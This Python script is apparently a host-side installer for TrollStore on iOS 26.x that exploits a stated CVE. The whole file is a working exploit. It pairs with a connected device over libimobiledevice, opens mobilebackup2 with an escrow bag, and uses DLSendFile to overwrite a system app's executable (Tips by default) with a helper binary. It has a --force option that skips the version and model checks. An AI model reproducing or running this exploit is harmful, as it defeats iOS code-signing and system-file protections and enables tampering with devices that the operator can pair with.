#!/usr/bin/env python3
"""Host-side TrollStore 3.2.0 installer for stock iOS 26.x (CVE-2026-84598).

Initial non-jailbroken release: supports A13/A14 devices (no TXM) on iOS
26.0-26.6.x. Uses libimobiledevice via ctypes (no pymobiledevice3). Writes a
signed helper over the target system app executable; the helper embeds
TrollStore.tar and installs TrollStore when launched.
"""
from __future__ import annotations

import argparse
import ctypes
import ctypes.util
import os
import plistlib
import sys
import time
from pathlib import Path
from typing import Any, Optional

# ---------------------------------------------------------------------------
# ctypes bindings
# ---------------------------------------------------------------------------

c_void_p = ctypes.c_void_p
c_char_p = ctypes.c_char_p
c_int = ctypes.c_int
c_uint = ctypes.c_uint
c_uint16 = ctypes.c_uint16
c_uint32 = ctypes.c_uint32
c_uint64 = ctypes.c_uint64

class PlistError(Exception):
    pass

class ServiceError(Exception):
    pass

class DeviceError(Exception):
    pass


def _load_lib(names: list[str]) -> ctypes.CDLL:
    candidates: list[str] = []
    for name in names:
        candidates.append(name)
        for base in ("/opt/homebrew/lib", "/usr/local/lib"):
            candidates.append(os.path.join(base, name))
    for name in candidates:
        try:
            return ctypes.CDLL(name)
        except OSError:
            continue
    for name in names:
        found = ctypes.util.find_library(name.split(".")[0])
        if found:
            try:
                return ctypes.CDLL(found)
            except OSError:
                pass
    raise OSError(f"cannot load any of {names}")


libplist = _load_lib(["libplist-2.0.dylib", "libplist-2.0.so.4", "libplist-2.0.so", "libplist"])
libimd = _load_lib(["libimobiledevice-1.0.dylib", "libimobiledevice-1.0.so.6", "libimobiledevice-1.0.so", "libimobiledevice"])

# libplist
libplist.plist_from_bin.argtypes = [c_char_p, c_uint32, ctypes.POINTER(c_void_p)]
libplist.plist_from_bin.restype = c_int
libplist.plist_to_bin.argtypes = [c_void_p, ctypes.POINTER(ctypes.POINTER(ctypes.c_char)), ctypes.POINTER(c_uint32)]
libplist.plist_to_bin.restype = c_int
libplist.plist_free.argtypes = [c_void_p]
libplist.plist_free.restype = None
libplist.plist_mem_free.argtypes = [c_void_p]
libplist.plist_mem_free.restype = None

# libimobiledevice
libimd.idevice_get_device_list.argtypes = [ctypes.POINTER(ctypes.POINTER(c_char_p)), ctypes.POINTER(c_int)]
libimd.idevice_get_device_list.restype = c_int
libimd.idevice_device_list_free.argtypes = [ctypes.POINTER(c_char_p)]
libimd.idevice_device_list_free.restype = c_int
libimd.idevice_new.argtypes = [ctypes.POINTER(c_void_p), c_char_p]
libimd.idevice_new.restype = c_int
libimd.idevice_free.argtypes = [c_void_p]
libimd.idevice_free.restype = c_int
libimd.lockdownd_client_new_with_handshake.argtypes = [c_void_p, ctypes.POINTER(c_void_p), c_char_p]
libimd.lockdownd_client_new_with_handshake.restype = c_int
libimd.lockdownd_client_free.argtypes = [c_void_p]
libimd.lockdownd_client_free.restype = c_int
libimd.lockdownd_get_value.argtypes = [c_void_p, c_char_p, c_char_p, ctypes.POINTER(c_void_p)]
libimd.lockdownd_get_value.restype = c_int
libimd.lockdownd_start_service.argtypes = [c_void_p, c_char_p, ctypes.POINTER(c_void_p)]
libimd.lockdownd_start_service.restype = c_int
libimd.lockdownd_start_service_with_escrow_bag.argtypes = [c_void_p, c_char_p, ctypes.POINTER(c_void_p)]
libimd.lockdownd_start_service_with_escrow_bag.restype = c_int
libimd.lockdownd_service_descriptor_free.argtypes = [c_void_p]
libimd.lockdownd_service_descriptor_free.restype = c_int
libimd.property_list_service_client_new.argtypes = [c_void_p, c_void_p, ctypes.POINTER(c_void_p)]
libimd.property_list_service_client_new.restype = c_int
libimd.property_list_service_client_free.argtypes = [c_void_p]
libimd.property_list_service_client_free.restype = c_int
libimd.property_list_service_send_binary_plist.argtypes = [c_void_p, c_void_p]
libimd.property_list_service_send_binary_plist.restype = c_int
libimd.property_list_service_receive_plist_with_timeout.argtypes = [c_void_p, ctypes.POINTER(c_void_p), c_uint]
libimd.property_list_service_receive_plist_with_timeout.restype = c_int
libimd.lockdownd_strerror.argtypes = [c_int]
libimd.lockdownd_strerror.restype = c_char_p


def _check(ret: int, what: str, err: int = 0) -> None:
    if ret != err:
        raise ServiceError(f"{what} failed: {ret}")


def py_to_plist(obj: Any) -> c_void_p:
    data = plistlib.dumps(obj, fmt=plistlib.FMT_BINARY)
    p = c_void_p()
    err = libplist.plist_from_bin(data, len(data), ctypes.byref(p))
    if err != 0 or not p.value:
        raise PlistError(f"plist_from_bin failed: {err}")
    return p


def plist_to_py(p: c_void_p) -> Any:
    if not p or not p.value:
        raise PlistError("null plist")
    buf = ctypes.POINTER(ctypes.c_char)()
    length = c_uint32()
    err = libplist.plist_to_bin(p, ctypes.byref(buf), ctypes.byref(length))
    if err != 0 or not buf:
        raise PlistError(f"plist_to_bin failed: {err}")
    try:
        data = ctypes.string_at(buf, length.value)
        return plistlib.loads(data)
    finally:
        libplist.plist_mem_free(ctypes.cast(buf, c_void_p))


def send_plist(client: c_void_p, obj: Any) -> None:
    p = py_to_plist(obj)
    try:
        err = libimd.property_list_service_send_binary_plist(client, p)
        if err != 0:
            raise ServiceError(f"send plist failed: {err}")
    finally:
        libplist.plist_free(p)


def recv_plist(client: c_void_p, timeout_ms: int = 30000) -> Any:
    p = c_void_p()
    err = libimd.property_list_service_receive_plist_with_timeout(client, ctypes.byref(p), timeout_ms)
    if err != 0:
        raise ServiceError(f"receive plist failed: {err} (timeout={timeout_ms}ms)")
    try:
        return plist_to_py(p)
    finally:
        libplist.plist_free(p)


# ---------------------------------------------------------------------------
# Device / lockdown helpers
# ---------------------------------------------------------------------------

def list_udids() -> list[str]:
    devs = ctypes.POINTER(c_char_p)()
    count = c_int()
    err = libimd.idevice_get_device_list(ctypes.byref(devs), ctypes.byref(count))
    if err != 0:
        raise DeviceError(f"idevice_get_device_list failed: {err}")
    try:
        return [devs[i].decode() for i in range(count.value)]
    finally:
        libimd.idevice_device_list_free(devs)


class Device:
    def __init__(self, udid: Optional[str]):
        if not udid:
            udids = list_udids()
            if not udids:
                raise DeviceError("no USB device found; connect and trust the device first")
            if len(udids) > 1:
                raise DeviceError("multiple devices found; pass --udid one of: " + ", ".join(udids))
            udid = udids[0]
        self.udid = udid
        self.device = c_void_p()
        err = libimd.idevice_new(ctypes.byref(self.device), udid.encode())
        if err != 0 or not self.device.value:
            raise DeviceError(f"idevice_new({udid}) failed: {err}")
        self.lockdown = c_void_p()
        err = libimd.lockdownd_client_new_with_handshake(self.device, ctypes.byref(self.lockdown), b"trollstore-installer")
        if err != 0 or not self.lockdown.value:
            msg = libimd.lockdownd_strerror(err)
            raise DeviceError(f"lockdown handshake failed: {err} ({msg.decode() if msg else '?'})")

    def close(self) -> None:
        if self.lockdown.value:
            libimd.lockdownd_client_free(self.lockdown)
            self.lockdown = c_void_p()
        if self.device.value:
            libimd.idevice_free(self.device)
            self.device = c_void_p()

    def get_value(self, key: str, domain: Optional[str] = None) -> Any:
        p = c_void_p()
        err = libimd.lockdownd_get_value(self.lockdown, domain.encode() if domain else None, key.encode(), ctypes.byref(p))
        if err != 0 or not p.value:
            raise DeviceError(f"lockdownd_get_value({key}) failed: {err}")
        try:
            return plist_to_py(p)
        finally:
            libplist.plist_free(p)

    def start_plist_service(self, name: str, escrow_bag: bool = False) -> c_void_p:
        service = c_void_p()
        if escrow_bag:
            err = libimd.lockdownd_start_service_with_escrow_bag(self.lockdown, name.encode(), ctypes.byref(service))
        else:
            err = libimd.lockdownd_start_service(self.lockdown, name.encode(), ctypes.byref(service))
        if err != 0 or not service.value:
            msg = libimd.lockdownd_strerror(err)
            raise ServiceError(f"start service {name} failed: {err} ({msg.decode() if msg else '?'})")
        client = c_void_p()
        try:
            err = libimd.property_list_service_client_new(self.device, service, ctypes.byref(client))
            if err != 0 or not client.value:
                raise ServiceError(f"property_list_service_client_new({name}) failed: {err}")
        finally:
            libimd.lockdownd_service_descriptor_free(service)
        return client


def close_plist_service(client: c_void_p) -> None:
    if client and client.value:
        libimd.property_list_service_client_free(client)


# ---------------------------------------------------------------------------
# Protocol
# ---------------------------------------------------------------------------

def lookup_app_path(device: Device, bundle_id: str) -> str:
    client = device.start_plist_service("com.apple.mobile.installation_proxy", escrow_bag=False)
    try:
        send_plist(client, {
            "Command": "Lookup",
            "ClientOptions": {
                "BundleIDs": [bundle_id],
                "ReturnAttributes": ["Path", "BundleContainer", "Container", "CFBundleIdentifier", "ApplicationType"],
            },
        })
        resp = recv_plist(client)
        if not isinstance(resp, dict):
            raise ServiceError(f"unexpected Lookup response: {resp!r}")
        result = resp.get("LookupResult") or {}
        info = result.get(bundle_id)
        if not info or not info.get("Path"):
            raise ServiceError(f"Lookup did not find {bundle_id}: {resp!r}")
        return info["Path"]
    finally:
        close_plist_service(client)


def device_link_handshake(client: c_void_p) -> None:
    msg = recv_plist(client)
    if not (isinstance(msg, list) and msg and msg[0] == "DLMessageVersionExchange"):
        raise ServiceError(f"expected DLMessageVersionExchange, got {msg!r}")
    major = msg[1] if len(msg) > 1 else 400
    send_plist(client, ["DLMessageVersionExchange", "DLVersionsOk", major])
    ready = recv_plist(client)
    if not (isinstance(ready, list) and ready and ready[0] == "DLMessageDeviceReady"):
        raise ServiceError(f"expected DLMessageDeviceReady, got {ready!r}")
    send_plist(client, ["DLMessageProcessMessage", {
        "MessageName": "Hello",
        "SupportedProtocolVersions": [2.0, 2.1],
    }])
    resp = recv_plist(client)
    if not (isinstance(resp, list) and len(resp) >= 2 and resp[0] == "DLMessageProcessMessage"
            and isinstance(resp[1], dict) and resp[1].get("ErrorCode") == 0):
        raise ServiceError(f"mobilebackup2 Hello failed: {resp!r}")


def send_file(client: c_void_p, target: str, data: bytes, chunk_size: int) -> None:
    total = len(data)
    offset = 0
    chunk_no = 0
    while offset < total:
        end = min(offset + chunk_size, total)
        chunk = data[offset:end]
        status = 2 if end >= total else 1
        send_plist(client, ["DLSendFile", chunk, {
            "DLFileDest": target,
            "DLFileStatusKey": status,
            "DLFileOffsetKey": offset,
        }])
        offset = end
        chunk_no += 1
        if status == 1:
            time.sleep(0.005)
    print(f"  wrote {target} ({total} bytes, {chunk_no} chunks)")


# Initial non-jailbroken release: A13/A14 iPhones and no-TXM iPads on iOS 26.x.
SUPPORTED_PRODUCT_TYPES = {
    # iPhone A13
    "iPhone12,1",  # iPhone 11
    "iPhone12,3",  # iPhone 11 Pro
    "iPhone12,5",  # iPhone 11 Pro Max
    "iPhone12,8",  # iPhone SE (2nd generation)
    # iPhone A14
    "iPhone13,1",  # iPhone 12 mini
    "iPhone13,2",  # iPhone 12
    "iPhone13,3",  # iPhone 12 Pro
    "iPhone13,4",  # iPhone 12 Pro Max
    # iPad A12X
    "iPad8,1", "iPad8,2", "iPad8,3", "iPad8,4",    # iPad Pro 11-inch (1st generation)
    "iPad8,5", "iPad8,6", "iPad8,7", "iPad8,8",    # iPad Pro 12.9-inch (3rd generation)
    # iPad A12Z
    "iPad8,9", "iPad8,10",                         # iPad Pro 11-inch (2nd generation)
    "iPad8,11", "iPad8,12",                        # iPad Pro 12.9-inch (4th generation)
    # iPad A12
    "iPad11,1", "iPad11,2",                        # iPad mini (5th generation)
    "iPad11,3", "iPad11,4",                        # iPad Air (3rd generation)
    "iPad11,6", "iPad11,7",                        # iPad (8th generation)
    # iPad A13
    "iPad12,1", "iPad12,2",                        # iPad (9th generation)
    # iPad A14
    "iPad13,1", "iPad13,2",                        # iPad Air (4th generation)
    "iPad13,18", "iPad13,19",                      # iPad (10th generation)
    # iPad M1 (no TXM on iOS 26.x)
    "iPad13,4", "iPad13,5", "iPad13,6", "iPad13,7",   # iPad Pro 11-inch (3rd generation)
    "iPad13,8", "iPad13,9", "iPad13,10", "iPad13,11", # iPad Pro 12.9-inch (5th generation)
    "iPad13,16", "iPad13,17",                         # iPad Air (5th generation)
}


def version_tuple(s: str) -> tuple[int, ...]:
    out = []
    for part in s.split("."):
        try:
            out.append(int(part))
        except ValueError:
            break
    return tuple(out)


def main(argv: Optional[list[str]] = None) -> int:
    here = Path(__file__).resolve().parent
    ap = argparse.ArgumentParser(description="Install TrollStore 3.2.0 on supported stock iOS 26.x (A13/A14, no TXM) via CVE-2026-84598")
    ap.add_argument("--udid", help="device UDID (optional if exactly one device is connected)")
    ap.add_argument("--bundle-id", default="com.apple.tips", help="system app bundle id to replace (default: com.apple.tips)")
    ap.add_argument("--executable", help="executable name inside the app bundle (default: basename of bundle path)")
    ap.add_argument("--helper", default=str(here / "assets" / "helper"), help="signed helper binary with embedded TrollStore.tar (default: assets/helper)")
    ap.add_argument("--chunk-size", type=int, default=256 * 1024, help="DLSendFile chunk size (default: 262144)")
    ap.add_argument("--dry-run", action="store_true", help="only look up and print target paths")
    ap.add_argument("--force", action="store_true", help="bypass iOS version check")
    args = ap.parse_args(argv)

    helper_path = Path(args.helper)
    if not helper_path.is_file():
        print(f"error: helper not found: {helper_path}", file=sys.stderr)
        return 2

    helper = helper_path.read_bytes()
    if not helper:
        print("error: empty helper", file=sys.stderr)
        return 2
    if args.chunk_size <= 0 or args.chunk_size > 512 * 1024:
        print("error: --chunk-size must be 1..524288", file=sys.stderr)
        return 2

    device: Optional[Device] = None
    mb_client: Optional[c_void_p] = None
    try:
        device = Device(args.udid)
        product_version = device.get_value("ProductVersion")
        product_type = device.get_value("ProductType")
        print(f"device: {device.udid} ({product_type}, iOS {product_version})")

        if not args.force:
            vt = version_tuple(str(product_version))
            if not vt or vt[0] != 26 or (len(vt) > 1 and vt[1] >= 7):
                print(f"error: iOS {product_version} is outside the supported iOS 26.0-26.6 range (use --force to override)", file=sys.stderr)
                return 3
            if str(product_type) not in SUPPORTED_PRODUCT_TYPES:
                print(
                    f"error: {product_type} is not supported by this initial release "
                    "(only A13/A14 iPhones and A12/A12X/A12Z/A13/A14/M1 iPads without TXM; "
                    "use --force to override)",
                    file=sys.stderr,
                )
                return 3

        app_path = lookup_app_path(device, args.bundle_id)
        exec_name = args.executable or Path(app_path).stem
        exec_path = f"{app_path}/{exec_name}"
        print(f"target app: {args.bundle_id}")
        print(f"  executable: {exec_path}")
        if args.dry_run:
            return 0

        # A single DLSendFile file per mobilebackup2 connection: the device closes
        # the DeviceLink after the final status=2 chunk. The helper embeds
        # TrollStore.tar, so only the executable write is needed.
        mb_client = device.start_plist_service("com.apple.mobilebackup2", escrow_bag=True)
        device_link_handshake(mb_client)
        print("mobilebackup2 DeviceLink ready")
        send_file(mb_client, exec_path, helper, args.chunk_size)
        time.sleep(0.3)
        print("done. Unlock the device and open the target app (Tips) to run the TrollStore Helper.")
        return 0
    except (DeviceError, ServiceError, PlistError) as e:
        print(f"error: {e}", file=sys.stderr)
        return 1
    finally:
        if mb_client is not None:
            close_plist_service(mb_client)
        if device is not None:
            device.close()


if __name__ == "__main__":
    raise SystemExit(main())
